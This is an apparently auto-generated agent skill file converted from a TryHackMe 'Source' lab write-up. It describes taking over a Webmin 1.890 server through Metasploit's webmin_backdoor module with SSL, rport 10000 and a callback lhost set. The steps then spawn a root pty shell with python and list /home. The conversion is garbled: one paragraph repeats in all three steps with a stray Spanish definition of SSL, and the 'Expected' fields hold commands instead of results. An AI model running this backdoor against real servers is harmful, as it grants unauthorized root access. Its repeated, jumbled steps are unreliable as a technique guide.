---
id: challenge-source-30a960
name: Source
description: 10000/tcp open http syn-ack MiniServ 1.890 (Webmin httpd)
category: web
triggers: [source, general, unknown]
tools: [python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-afa1ddced818
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Source

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-afa1ddced818.json` (`TECH-529E899EF951509B`)
**Source validation:** `imported`

## When to use

- Source
- general
- Unknown

## Steps

### 1. metasploit

There are several exploits that will require valid credentials, that we don’t have. Let’s use the webmin_backdoor exploit, which does not require credentials. SSL Es el acrónimo de Secure Sockets Layer, capa de sockets seguros. Protocolo para navegadores web y servidores que permite la autenticación, encriptación y desencriptación de datos enviados a través de Internet. This exploit directly gives us a privileged shell and we don’t even need a privesc* root@source:/usr/share/webmin/# ==<REDACTED_FLAG> Documented artifact: whoami

**Expected:** msfconsole -q ... use 5 ... show options ... set rhost *machine-ip* ... set ssl true ... set rport 10000 ... set lhost *vpn-ip* ... run ... which python

### 2. metasploit (command 2)

There are several exploits that will require valid credentials, that we don’t have. Let’s use the webmin_backdoor exploit, which does not require credentials. SSL Es el acrónimo de Secure Sockets Layer, capa de sockets seguros. Protocolo para navegadores web y servidores que permite la autenticación, encriptación y desencriptación de datos enviados a través de Internet. This exploit directly gives us a privileged shell and we don’t even need a privesc* root@source:/usr/share/webmin/# ==<REDACTED_FLAG>

```bash
python -c "import pty;pty.spawn('/bin/bash')"
```

**Expected:** msfconsole -q ... use 5 ... show options ... set rhost *machine-ip* ... set ssl true ... set rport 10000 ... set lhost *vpn-ip* ... run ... which python

### 3. metasploit (command 3)

There are several exploits that will require valid credentials, that we don’t have. Let’s use the webmin_backdoor exploit, which does not require credentials. SSL Es el acrónimo de Secure Sockets Layer, capa de sockets seguros. Protocolo para navegadores web y servidores que permite la autenticación, encriptación y desencriptación de datos enviados a través de Internet. This exploit directly gives us a privileged shell and we don’t even need a privesc* root@source:/usr/share/webmin/# ==<REDACTED_FLAG>

```bash
ls -l /home
```

**Expected:** msfconsole -q ... use 5 ... show options ... set rhost *machine-ip* ... set ssl true ... set rport 10000 ... set lhost *vpn-ip* ... run ... which python

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
